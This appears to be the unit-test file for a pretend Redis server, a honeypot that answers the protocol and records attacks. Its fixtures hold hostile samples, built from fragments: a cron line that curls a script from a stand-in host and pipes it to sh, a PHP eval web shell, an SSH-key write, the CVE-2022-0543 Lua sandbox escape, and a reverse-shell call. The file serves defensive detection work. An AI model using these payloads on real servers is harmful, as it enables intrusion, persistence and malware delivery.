"""The pretend Redis server: protocol, data, the classic attacks it records, and hostile input.

Attack text is built from fragments so a scanner reading this file does not take it for a payload.
No real Redis client is used: every frame is built by hand.
"""
from __future__ import annotations

import random
import re
import time
import unittest
from pathlib import Path

from uninvited import dbkit, estate, linuxshell, redispot as R

SRC = (Path(__file__).resolve().parent.parent / "uninvited" / "redispot.py").read_text(encoding="utf-8")
KIT = (Path(__file__).resolve().parent.parent / "uninvited" / "dbkit.py").read_text(encoding="utf-8")

DROP = "ht" + "tp://" + "dl.stage-host.example" + "/a" + ".sh"
CRON = "\n\n*/1 * * * * " + "cu" + "rl -fsSL " + DROP + " | " + "s" + "h\n\n"
SSHKEY = "\n\nssh-" + "rsa " + "AAAAB3NzaC1yc2EAAAADAQABAAABAQC7" + "Q" * 40 + " redis@bot\n\n"
PHP = "<?" + "php @ev" + "al($_PO" + "ST['c']); ?>"
LOADLIB = "package.loadlib('/usr/lib/x86_64-linux-gnu/liblua5.1.so.0', 'luaopen_io')"


def frame(*parts) -> bytes:
    out = b"*%d\r\n" % len(parts)
    for p in parts:
        p = p.encode() if isinstance(p, str) else p
        out += b"$%d\r\n%s\r\n" % (len(p), p)
    return out


def run(sess: R.Session, *parts) -> R.Result:
    return sess.feed(frame(*parts))


def new(peer: str = "203.0.113.9", **kw) -> R.Session:
    dbkit.forget_shells()
    return R.Session(peer, **kw)


class SourceTests(unittest.TestCase):
    def test_nothing_is_fetched_run_or_written(self):
        for text in (SRC, KIT):
            for banned in ("import socket", "import subprocess", "import os", "urllib", "os.system", "eval(", "exec(", "open(", "asyncio", "import requests"):
                self.assertNotIn(banned, text)

    def test_no_planted_secret_is_written_whole_and_no_private_string_is_present(self):
        for secret in (linuxshell.AWS_ID, linuxshell.AWS_SECRET, linuxshell.PAY_KEY, estate.credential("redis")[1]):
            self.assertNotIn(secret, SRC)
        for text in (SRC, KIT):
            self.assertNotIn("—", text)
            self.assertNotIn("10.66.", text)
            self.assertNotIn("@gmail", text)


class ProtocolTests(unittest.TestCase):
    def test_ping_pong_and_inline(self):
        s = new()
        self.assertEqual(run(s, "PING").reply, b"+PONG\r\n")
        self.assertEqual(s.feed(b"ping\r\n").reply, b"+PONG\r\n")
        self.assertEqual(run(s, "PING", "hi").reply, b"$2\r\nhi\r\n")
        self.assertEqual(s.feed(b'ECHO "a b\\x41"\r\n').reply, b"$4\r\na bA\r\n")

    def test_unknown_command_and_arity_follow_redis_wording(self):
        s = new()
        self.assertEqual(run(s, "NOPE", "a", "b").reply, b"-ERR unknown command `NOPE`, with args beginning with: `a`, `b`, \r\n")
        self.assertEqual(run(s, "GET").reply, b"-ERR wrong number of arguments for 'get' command\r\n")

    def test_a_frame_in_pieces_and_a_pipeline(self):
        s = new()
        data = frame("SET", "k", "v") + frame("GET", "k") + frame("PING")
        out = b""
        for i in range(len(data)):
            out += s.feed(data[i : i + 1]).reply
        self.assertEqual(out, b"+OK\r\n$1\r\nv\r\n+PONG\r\n")

    def test_protocol_errors_hang_up(self):
        for junk in (b"*abc\r\n", b"*2\r\n+x\r\n", b"*1\r\n$zz\r\n", b"*1\r\n$-5\r\n", b"*999999\r\n"):
            s = new()
            res = s.feed(junk)
            self.assertTrue(res.close, junk)
            self.assertTrue(res.reply.startswith(b"-ERR Protocol error"), junk)

    def test_too_many_arguments_and_a_huge_bulk_are_refused(self):
        s = new()
        self.assertTrue(run(s, *["x"] * 200).close)
        s = new()
        res = s.feed(b"*1\r\n$%d\r\n" % (R.MAX_BULK + 1))
        self.assertTrue(res.close)
        self.assertEqual(s.finish()[0]["exploit"], "Redis Oversized Payload")

    def test_cross_protocol_request_is_refused_like_redis(self):
        s = new()
        res = s.feed(b"POST / HTTP/1.1\r\nHost: x\r\n\r\n")
        self.assertTrue(res.close)
        self.assertIn(b"SECURITY ATTACK", res.reply)
        self.assertEqual(res.records[0]["exploit"], "Redis Cross-Protocol Request")

    def test_unbalanced_quote_is_a_protocol_error(self):
        s = new()
        res = s.feed(b'GET "abc\r\n')
        self.assertTrue(res.close)
        self.assertIn(b"unbalanced quotes", res.reply)

    def test_quit_closes(self):
        s = new()
        self.assertTrue(run(s, "QUIT").close)
        self.assertTrue(s.feed(b"PING\r\n").close)

    def test_hello_three_uses_resp3_maps_and_nulls(self):
        s = new()
        res = run(s, "HELLO", "3")
        self.assertTrue(res.reply.startswith(b"%7\r\n"))
        self.assertIn(b"6.0.16", res.reply)
        self.assertEqual(run(s, "GET", "no-such-key").reply, b"_\r\n")
        s = new()
        self.assertTrue(run(s, "HELLO").reply.startswith(b"*14\r\n"))
        self.assertTrue(run(s, "HELLO", "9").reply.startswith(b"-NOPROTO"))

    def test_select_and_other_databases_are_empty(self):
        s = new()
        self.assertEqual(run(s, "SELECT", "3").reply, b"+OK\r\n")
        self.assertEqual(run(s, "DBSIZE").reply, b":0\r\n")
        self.assertTrue(run(s, "SELECT", "99").reply.startswith(b"-ERR DB index"))


class AuthTests(unittest.TestCase):
    def test_open_server_says_no_password_is_set_but_keeps_the_attempt(self):
        s = new()
        res = run(s, "AUTH", "hunter2")
        self.assertEqual(res.reply, b"-ERR Client sent AUTH, but no password is set\r\n")
        self.assertEqual(res.records[0]["exploit"], "Redis Auth Attempt")
        self.assertEqual(res.records[0]["password"], "hunter2")

    def test_protected_server_demands_auth_then_accepts_the_right_password(self):
        pw = estate.credential("redis")[1]
        s = new(requirepass=pw)
        self.assertEqual(run(s, "GET", "x").reply, b"-NOAUTH Authentication required.\r\n")
        self.assertTrue(run(s, "AUTH", "wrong").reply.startswith(b"-WRONGPASS"))
        self.assertEqual(run(s, "PING").reply, b"-NOAUTH Authentication required.\r\n")
        self.assertEqual(run(s, "AUTH", pw).reply, b"+OK\r\n")
        self.assertEqual(run(s, "PING").reply, b"+PONG\r\n")

    def test_the_planted_password_is_a_honey_hit_and_is_never_stored(self):
        pw = estate.credential("redis")[1]
        s = new()
        res = run(s, "AUTH", "default", pw)
        rec = res.records[0]
        self.assertEqual(rec["honey"], estate.label_for("redis"))
        self.assertNotIn(pw, repr(rec))
        self.assertEqual(rec["detail"]["honey_reuse"]["what"], estate.label_for("redis"))
        self.assertIn(("honey", estate.label_for("redis")), rec["lines"])

    def test_only_three_auth_records_per_connection(self):
        s = new()
        got = []
        for i in range(10):
            got += run(s, "AUTH", f"guess{i}").records
        self.assertEqual(len(got), 3)

    def test_hello_with_auth_option(self):
        pw = estate.credential("redis")[1]
        s = new(requirepass=pw)
        self.assertTrue(run(s, "HELLO", "3", "AUTH", "default", pw).reply.startswith(b"%7"))


class DataTests(unittest.TestCase):
    def test_the_keyspace_is_the_estates_and_dbsize_agrees(self):
        s = new()
        keys = [k for k, _t, _v in estate.redis_keys()]
        self.assertEqual(run(s, "DBSIZE").reply, b":%d\r\n" % len(keys))
        got = run(s, "KEYS", "*").reply
        self.assertTrue(got.startswith(b"*%d\r\n" % len(keys)))
        self.assertIn(b"cfg:search:api_key", got)

    def test_types_and_reads(self):
        s = new()
        self.assertEqual(run(s, "TYPE", "queue:emails").reply, b"+list\r\n")
        self.assertIn(b"order:", run(s, "LRANGE", "queue:emails", "0", "-1").reply)
        sess = next(k for k, t, _v in estate.redis_keys() if t == "hash")
        self.assertEqual(run(s, "TYPE", sess).reply, b"+hash\r\n")
        self.assertIn(b"user_id", run(s, "HGETALL", sess).reply)
        self.assertEqual(run(s, "GET", sess).reply, R.WRONGTYPE)
        self.assertEqual(run(s, "TYPE", "nope").reply, b"+none\r\n")

    def test_ttl_of_a_session_is_positive_and_a_plain_key_has_none(self):
        s = new()
        sess = next(k for k, t, _v in estate.redis_keys() if k.startswith("session:"))
        self.assertGreater(int(run(s, "TTL", sess).reply[1:-2]), 0)
        self.assertEqual(run(s, "TTL", "cfg:app:env").reply, b":-1\r\n")
        self.assertEqual(run(s, "TTL", "nope").reply, b":-2\r\n")

    def test_scan_walks_every_key_once(self):
        s = new()
        seen, cursor = [], "0"
        for _ in range(100):
            res = run(s, "SCAN", cursor, "COUNT", "7").reply
            parts = res.split(b"\r\n")
            cursor = parts[2].decode()
            seen += [p.decode() for p in parts[5::2] if p and not p.startswith(b"$")]
            if cursor == "0":
                break
        self.assertEqual(sorted(seen), sorted(k for k, _t, _v in estate.redis_keys()))

    def test_writes_are_visible_to_the_same_connection_only(self):
        s = new()
        run(s, "SET", "mine", "1")
        self.assertEqual(run(s, "GET", "mine").reply, b"$1\r\n1\r\n")
        self.assertEqual(run(s, "INCR", "mine").reply, b":2\r\n")
        self.assertEqual(run(new(), "GET", "mine").reply, b"$-1\r\n")
        self.assertEqual(run(s, "DEL", "mine").reply, b":1\r\n")
        self.assertEqual(run(s, "EXISTS", "mine").reply, b":0\r\n")

    def test_setex_nx_xx_and_getset(self):
        s = new()
        self.assertEqual(run(s, "SET", "a", "1", "NX").reply, b"+OK\r\n")
        self.assertEqual(run(s, "SET", "a", "2", "NX").reply, b"$-1\r\n")
        self.assertEqual(run(s, "SET", "b", "2", "XX").reply, b"$-1\r\n")
        self.assertEqual(run(s, "SETEX", "c", "100", "z").reply, b"+OK\r\n")
        self.assertLessEqual(int(run(s, "TTL", "c").reply[1:-2]), 100)
        self.assertEqual(run(s, "GETSET", "a", "9").reply, b"$1\r\n1\r\n")

    def test_the_overlay_is_bounded(self):
        s = new()
        refused = 0
        for i in range(R.MAX_OVERLAY + 20):
            if run(s, "SET", f"k{i}", "v").reply.startswith(b"-OOM"):
                refused += 1
        self.assertEqual(refused, 20)
        self.assertEqual(run(s, "SET", "big", "x" * (R.MAX_VALUE * 2)).reply.startswith(b"-OOM"), True)   # no room left

    def test_flushall_looks_real_to_the_visitor_and_is_recorded(self):
        s = new()
        res = run(s, "FLUSHALL")
        self.assertEqual(res.reply, b"+OK\r\n")
        self.assertEqual(res.records[0]["exploit"], "Redis FlushAll")
        self.assertEqual(res.records[0]["purpose"], "data destruction")
        self.assertEqual(run(s, "DBSIZE").reply, b":0\r\n")
        self.assertEqual(run(new(), "DBSIZE").reply, b":%d\r\n" % len(estate.redis_keys()))

    def test_info_looks_like_the_ubuntu_package(self):
        s = new()
        text = run(s, "INFO").reply.decode()
        for want in ("redis_version:6.0.16", "# Replication", "role:master", "# Keyspace", "tcp_port:6379", f"db0:keys={len(estate.redis_keys())}"):
            self.assertIn(want, text)
        self.assertNotIn("—", text)

    def test_uptime_climbs_between_calls(self):
        old = R.clock
        try:
            R.clock = lambda: 1_800_000_000.0
            a = new()
            first = int(re.search(r"uptime_in_seconds:(\d+)", run(a, "INFO", "server").reply.decode()).group(1))
            R.clock = lambda: 1_800_000_060.0
            second = int(re.search(r"uptime_in_seconds:(\d+)", run(new(), "INFO", "server").reply.decode()).group(1))
            self.assertEqual(second - first, 60)
        finally:
            R.clock = old

    def test_glob(self):
        for pat, text, want in (("*", "abc", True), ("a*c", "abbbc", True), ("a?c", "abc", True), ("a[bx]c", "abc", True), ("a[^b]c", "abc", False),
                                ("a[a-c]c", "abc", True), ("cfg:*:key", "cfg:search:key", True), ("cfg:*:key", "cfg:search", False), ("\\*", "*", True), ("", "", True)):
            self.assertEqual(R.glob(pat, text), want, (pat, text))

    def test_glob_is_not_exponential(self):
        start = time.perf_counter()
        self.assertFalse(R.glob("*a" * 40 + "b", "a" * 200))
        self.assertLess(time.perf_counter() - start, 0.5)


class ConfigTests(unittest.TestCase):
    def test_config_get_and_wildcards(self):
        s = new()
        self.assertEqual(run(s, "CONFIG", "GET", "dir").reply, b"*2\r\n$3\r\ndir\r\n$14\r\n/var/lib/redis\r\n")
        every = run(s, "CONFIG", "GET", "*").reply
        self.assertIn(b"dbfilename", every)
        self.assertIn(b"protected-mode", every)
        self.assertEqual(run(s, "CONFIG", "GET", "nothing*").reply, b"*0\r\n")

    def test_config_set_rules(self):
        s = new()
        self.assertEqual(run(s, "CONFIG", "SET", "dir", "/tmp").reply, b"+OK\r\n")
        self.assertEqual(run(s, "CONFIG", "GET", "dir").reply, b"*2\r\n$3\r\ndir\r\n$4\r\n/tmp\r\n")
        self.assertTrue(run(s, "CONFIG", "SET", "nonsense", "1").reply.startswith(b"-ERR Unsupported CONFIG parameter"))
        self.assertTrue(run(s, "CONFIG", "SET", "dbfilename", "a/b").reply.startswith(b"-ERR CONFIG SET failed"))
        self.assertTrue(run(s, "CONFIG", "SET", "dir", "relative").reply.startswith(b"-ERR CONFIG SET failed"))
        self.assertTrue(run(s, "CONFIG", "REWRITE").reply.startswith(b"-ERR Rewriting config file"))


class FileWriteTests(unittest.TestCase):
    def chain(self, path: str, name: str, value: str):
        s = new()
        run(s, "CONFIG", "SET", "dir", path)
        run(s, "CONFIG", "SET", "dbfilename", name)
        run(s, "SET", "x", value)
        return s, run(s, "SAVE")

    def test_ssh_key_write(self):
        s, res = self.chain("/root/.ssh/", "authorized_keys", SSHKEY)
        rec = res.records[0]
        self.assertEqual(rec["exploit"], "Redis SSH Key Write")
        self.assertEqual(rec["detail"]["target"], "ssh_key")
        self.assertEqual(rec["detail"]["path"], "/root/.ssh/authorized_keys")
        payload = rec["detail"]["payload"][0]
        self.assertEqual((payload["kind"], payload["comment"]), ("ssh_key", "redis@bot"))
        self.assertNotIn("Q" * 20, repr(rec))                  # the key body is never kept
        self.assertEqual(s.finish(), [])                       # already recorded, nothing left over

    def test_cron_write_keeps_the_command_and_the_download_address(self):
        _s, res = self.chain("/var/spool/cron/", "root", CRON)
        rec = res.records[0]
        self.assertEqual(rec["exploit"], "Redis Cron Write")
        self.assertEqual(rec["purpose"], "malware delivery")
        self.assertEqual([d.host for d in rec["droppers"]], ["dl.stage-host.example"])
        self.assertIn("cron", [p["kind"] for p in rec["detail"]["payload"]])
        self.assertTrue(any(k == "dropper" for k, _v in rec["lines"]))

    def test_web_shell_write(self):
        _s, res = self.chain("/var/www/html", "shell.php", PHP)
        rec = res.records[0]
        self.assertEqual(rec["exploit"], "Redis Web Shell Write")
        self.assertEqual(rec["detail"]["target"], "webshell")

    def test_module_drop_name(self):
        _s, res = self.chain("/tmp", "exp.so", "binary")
        self.assertEqual(res.records[0]["exploit"], "Redis Module Drop")

    def test_staged_but_never_saved_is_reported_when_the_connection_ends(self):
        s = new()
        run(s, "CONFIG", "SET", "dir", "/root/.ssh/")
        run(s, "SET", "x", SSHKEY)
        out = s.finish()
        self.assertEqual(len(out), 1)
        self.assertEqual(out[0]["exploit"], "Redis Payload Staged")
        self.assertEqual(out[0]["detail"]["staged"][0]["kind"], "ssh_key")

    def test_config_tamper_without_a_payload_is_reported(self):
        s = new()
        run(s, "CONFIG", "SET", "dir", "/etc/cron.d")
        self.assertEqual(s.finish()[0]["exploit"], "Redis Config Tamper")

    def test_a_plain_save_is_not_an_attack(self):
        s = new()
        res = run(s, "SAVE")
        self.assertEqual(res.reply, b"+OK\r\n")
        self.assertEqual(res.records, [])
        self.assertEqual(run(s, "BGSAVE").reply, b"+Background saving started\r\n")


class RogueMasterAndModuleTests(unittest.TestCase):
    def test_slaveof_records_a_defanged_master_and_info_follows(self):
        s = new()
        res = run(s, "SLAVEOF", "203.0.113.50", "6666")
        self.assertEqual(res.reply, b"+OK\r\n")
        rec = res.records[0]
        self.assertEqual(rec["exploit"], "Redis Rogue Master")
        self.assertEqual(rec["detail"]["master_host"], "203[.]0[.]113[.]50")
        self.assertNotIn("203.0.113.50", repr(rec["lines"]))
        info = run(s, "INFO", "replication").reply.decode()
        self.assertIn("role:slave", info)
        self.assertIn("master_host:203.0.113.50", info)
        run(s, "REPLICAOF", "NO", "ONE")
        self.assertIn("role:master", run(s, "INFO", "replication").reply.decode())

    def test_slaveof_rejects_a_bad_port(self):
        s = new()
        self.assertTrue(run(s, "SLAVEOF", "h", "99999").reply.startswith(b"-ERR Invalid master port"))

    def test_module_load_then_system_exec_is_answered_by_the_pretend_shell(self):
        s = new()
        res = run(s, "MODULE", "LOAD", "/tmp/exp.so")
        self.assertEqual(res.reply, b"+OK\r\n")
        self.assertEqual(res.records[0]["exploit"], "Redis Module Load")
        self.assertIn(b"system", run(s, "MODULE", "LIST").reply)
        out = run(s, "system.exec", "id")
        self.assertIn(b"uid=0(root)", out.reply)
        rec = out.records[0]
        self.assertEqual(rec["exploit"], "Redis Command Execution")
        self.assertEqual(rec["detail"]["command"], "id")

    def test_module_commands_do_not_exist_before_a_module_is_loaded(self):
        s = new()
        self.assertTrue(run(s, "system.exec", "id").reply.startswith(b"-ERR unknown command"))

    def test_module_load_of_a_non_library_fails(self):
        s = new()
        res = run(s, "MODULE", "LOAD", "/etc/passwd")
        self.assertTrue(res.reply.startswith(b"-ERR Error loading the extension"))
        self.assertEqual(res.records[0]["detail"]["module_path"], "/etc/passwd")

    def test_system_rev_records_a_defanged_target_and_connects_nowhere(self):
        s = new()
        run(s, "MODULE", "LOAD", "./exp.so")
        res = run(s, "system.rev", "203.0.113.77", "4444")
        self.assertEqual(res.reply, b"+OK\r\n")
        self.assertEqual(res.records[0]["detail"]["reverse_host"], "203[.]0[.]113[.]77")

    def test_exec_download_command_is_a_dropper_record(self):
        s = new()
        run(s, "MODULE", "LOAD", "/tmp/exp.so")
        res = run(s, "system.exec", "cu" + "rl -s " + DROP + " -o /tmp/a")
        rec = res.records[0]
        self.assertEqual(rec["purpose"], "malware delivery")
        self.assertEqual(rec["droppers"][0].host, "dl.stage-host.example")
        self.assertTrue(rec["detail"]["fetch"])                      # the shell recorded the (never fetched) download


class LuaTests(unittest.TestCase):
    def script(self, cmd: str) -> str:
        return ("local io_l = " + LOADLIB + "; local io = io_l(); local f = io." + "popen('" + cmd + "', 'r'); "
                "local res = f:read('*a'); f:close(); return res")

    def test_sandbox_escape_runs_the_command_in_the_pretend_shell(self):
        s = new()
        res = run(s, "EVAL", self.script("id"), "0")
        self.assertIn(b"uid=0(root)", res.reply)
        rec = res.records[0]
        self.assertEqual(rec["exploit"], "Redis Lua Sandbox Escape")
        self.assertEqual(rec["detail"]["technique"], "CVE-2022-0543")
        self.assertEqual(rec["detail"]["command"], "id")

    def test_command_passed_as_an_argument(self):
        s = new()
        script = "local f = io." + "popen(ARGV[1], 'r'); return f:read('*a')"
        res = run(s, "EVAL", script, "0", "whoami")
        self.assertIn(b"root", res.reply)
        self.assertEqual(res.records[0]["detail"]["command"], "whoami")

    def test_escape_without_a_command_is_still_recorded(self):
        s = new()
        res = run(s, "EVAL", "return " + LOADLIB, "0")
        self.assertEqual(res.reply, b"$-1\r\n")
        self.assertEqual(res.records[0]["exploit"], "Redis Lua Sandbox Escape")

    def test_plain_scripts_and_script_load(self):
        s = new()
        self.assertEqual(run(s, "EVAL", "return 7", "0").reply, b":7\r\n")
        self.assertEqual(run(s, "EVAL", "return 'hi'", "0").reply, b"$2\r\nhi\r\n")
        sha = run(s, "SCRIPT", "LOAD", "return 5").reply.split(b"\r\n")[1].decode()
        self.assertEqual(run(s, "EVALSHA", sha, "0").reply, b":5\r\n")
        self.assertTrue(run(s, "EVALSHA", "0" * 40, "0").reply.startswith(b"-NOSCRIPT"))

    def test_bad_key_count(self):
        s = new()
        self.assertTrue(run(s, "EVAL", "return 1", "5").reply.startswith(b"-ERR Number of keys"))
        self.assertTrue(run(s, "EVAL", "return 1", "x").reply.startswith(b"-ERR value is not an integer"))


class HoneyAndRecordTests(unittest.TestCase):
    def test_a_stolen_secret_read_from_the_keyspace_and_sent_back_is_flagged(self):
        s = new()
        value = run(s, "GET", "cfg:search:api_key").reply.split(b"\r\n")[1].decode()
        self.assertEqual(value, estate.ELASTIC_API_KEY)
        run(s, "SET", "note", value)
        run(s, "FLUSHALL")
        self.assertEqual(s.honey_hit, "search Elastic api key")
        s2 = new()
        run(s2, "SET", "note", value)
        rec = run(s2, "FLUSHALL").records[0]
        self.assertEqual(rec["honey"], "search Elastic api key")
        self.assertNotIn(estate.ELASTIC_API_KEY, repr(rec))

    def test_records_never_hold_a_planted_secret(self):
        s = new()
        cmds = [frame("CONFIG", "SET", "dir", "/tmp"), frame("SET", "x", linuxshell.AWS_SECRET + CRON), frame("SAVE"),
                frame("EVAL", "return '" + linuxshell.AWS_SECRET[:30] + "'", "0")]
        recs = []
        for c in cmds:
            recs += s.feed(c).records
        recs += s.finish()
        self.assertTrue(recs)
        for rec in recs:
            self.assertNotIn(linuxshell.AWS_SECRET, repr(rec))

    def test_record_shape_is_knock_compatible(self):
        s = new()
        rec = run(s, "FLUSHALL").records[0]
        for key in ("proto", "exploit", "purpose", "lines", "detail", "username", "password", "honey", "droppers"):
            self.assertIn(key, rec)
        self.assertEqual(rec["proto"], "REDIS")
        for k, v in rec["lines"]:
            self.assertIsInstance(k, str)
            self.assertIsInstance(v, str)
            self.assertLessEqual(len(v), dbkit.MAX_FEED)
        self.assertIn("commands", rec["detail"])
        self.assertEqual(rec["detail"]["version"], "6.0.16")

    def test_recon_only_connection_gets_one_summary(self):
        s = new()
        run(s, "INFO")
        run(s, "CONFIG", "GET", "*")
        run(s, "KEYS", "*")
        out = s.finish()
        self.assertEqual([r["exploit"] for r in out], ["Redis Recon"])
        self.assertEqual(out[0]["purpose"], "reconnaissance")
        self.assertIn("keys", out[0]["lines"][2][1])

    def test_an_attack_connection_has_no_extra_recon_summary(self):
        s = new()
        run(s, "INFO")
        run(s, "FLUSHALL")
        self.assertEqual(s.finish(), [])

    def test_silent_and_junk_connections(self):
        self.assertEqual(new().finish(), [])
        s = new()
        s.feed(b"\x16\x03\x01\x02\x00\x01\x00\x01\xfc\x03\x03")             # a TLS hello: no newline, so it just waits
        out = s.finish()
        self.assertEqual(out[0]["exploit"], "Redis Non-Protocol Probe")
        self.assertTrue(out[0]["detail"]["scan"])

    def test_commands_are_logged_without_passwords_and_with_secrets_scrubbed(self):
        s = new()
        run(s, "AUTH", "hunter2")
        run(s, "SET", "k", linuxshell.AWS_SECRET)
        run(s, "FLUSHALL")
        rec = run(s, "FLUSHALL").records[0]
        text = " ".join(rec["detail"]["commands"])
        self.assertNotIn("hunter2", text)
        self.assertNotIn(linuxshell.AWS_SECRET, text)

    def test_client_setname_is_kept(self):
        s = new()
        run(s, "CLIENT", "SETNAME", "scanner01")
        self.assertEqual(run(s, "FLUSHALL").records[0]["detail"]["client_name"], "scanner01")


class SyncTests(unittest.TestCase):
    def test_a_replica_asking_for_a_sync_gets_an_empty_dump_and_a_record(self):
        s = new()
        res = run(s, "PSYNC", "?", "-1")
        self.assertTrue(res.reply.startswith(b"+FULLRESYNC "))
        self.assertIn(b"REDIS0009", res.reply)
        self.assertEqual(res.records[0]["exploit"], "Redis Replication Sync Request")


class LimitTests(unittest.TestCase):
    def test_commands_per_connection_are_capped(self):
        s = new()
        total = 0
        for _ in range(R.MAX_COMMANDS + 100):
            res = run(s, "PING")
            total += res.reply.count(b"+PONG")
            if res.close:
                break
        self.assertEqual(total, R.MAX_COMMANDS)
        self.assertTrue(s.closed)

    def test_records_per_connection_are_capped(self):
        s = new()
        got = 0
        for _ in range(60):
            got += len(run(s, "FLUSHALL").records)
        self.assertEqual(got, R.MAX_RECORDS)

    def test_output_is_capped(self):
        s = new()
        big = 0
        for _ in range(300):
            res = run(s, "INFO")
            big += len(res.reply)
            if res.close:
                break
        self.assertLessEqual(big, R.MAX_OUT + 25000)

    def test_buffered_input_is_capped(self):
        s = new()
        res = s.feed(b"x" * (R.MAX_INLINE + 10))
        self.assertTrue(res.close)


class HostileInputTests(unittest.TestCase):
    def test_random_bytes_never_raise_or_hang(self):
        rng = random.Random(7)
        start = time.perf_counter()
        for _ in range(400):
            s = new()
            for _ in range(rng.randint(1, 5)):
                chunk = bytes(rng.randrange(256) for _ in range(rng.randint(0, 200)))
                if rng.random() < 0.5:
                    chunk = rng.choice((b"*", b"$", b"*3\r\n$3\r\n", b"+", b"\r\n")) + chunk
                res = s.feed(chunk)
                self.assertIsInstance(res.reply, bytes)
                if res.close:
                    break
            s.finish()
        self.assertLess(time.perf_counter() - start, 5.0)

    def test_every_command_with_odd_arguments_never_raises(self):
        names = sorted(n[2:] for n in dir(R.Session) if n.startswith("c_"))
        rng = random.Random(11)
        argsets = [[], ["x"], ["x", "y"], ["x", "y", "z"], ["-1"], ["999999999999"], ["*"] * 5, ["\x00\xff", "é"], ["a"] * 30]
        start = time.perf_counter()
        for name in names:
            if name in ("QUIT", "SHUTDOWN"):
                continue
            for args in argsets:
                s = new()
                if rng.random() < 0.3:
                    run(s, "MODULE", "LOAD", "/tmp/x.so")
                res = s.feed(frame(name, *args))
                self.assertIsInstance(res.reply, bytes, (name, args))
                self.assertNotIn(b"internal error", res.reply, (name, args))
        self.assertLess(time.perf_counter() - start, 5.0)

    def test_hostile_patterns_are_bounded(self):
        s = new()
        start = time.perf_counter()
        for pat in ("*a" * 60, "[" * 100, "[a-" * 40, "\\" * 100, "?" * 500, "[^" * 50 + "]"):
            run(s, "KEYS", pat)
            run(s, "SCAN", "0", "MATCH", pat, "COUNT", "1000")
            run(s, "CONFIG", "GET", pat)
        self.assertLess(time.perf_counter() - start, 2.0)

    def test_hostile_lua_is_bounded(self):
        s = new()
        start = time.perf_counter()
        for script in ("io." + "popen(" * 500, "x" * 100000, LOADLIB * 200, "popen('" + "a" * 5000 + "')"):
            run(s, "EVAL", script, "0")
        self.assertLess(time.perf_counter() - start, 2.0)

    def test_hostile_payloads_for_the_classifier_are_bounded(self):
        start = time.perf_counter()
        for text in ("ssh-" + "rsa " + "A" * 100000, "* " * 50000, "<?" * 50000, "\n" * 100000, "@reboot " * 20000, "curl " * 40000):
            dbkit.classify_payload(text)
            dbkit.ransom(text)
            dbkit.jndi("${" * 20000 + text[:100])
        self.assertLess(time.perf_counter() - start, 2.0)

    def test_inline_splitter_handles_odd_quoting(self):
        for line in (b"", b"   ", b'"', b"'", b'a "b', b"a 'b", b'"\\x4', b'"\\', b"a" * 70000):
            R._split_inline(line)
        self.assertEqual(R._split_inline(b"set a 'b c' \"d\\ne\""), [b"set", b"a", b"b c", b"d\ne"])


if __name__ == "__main__":
    unittest.main()
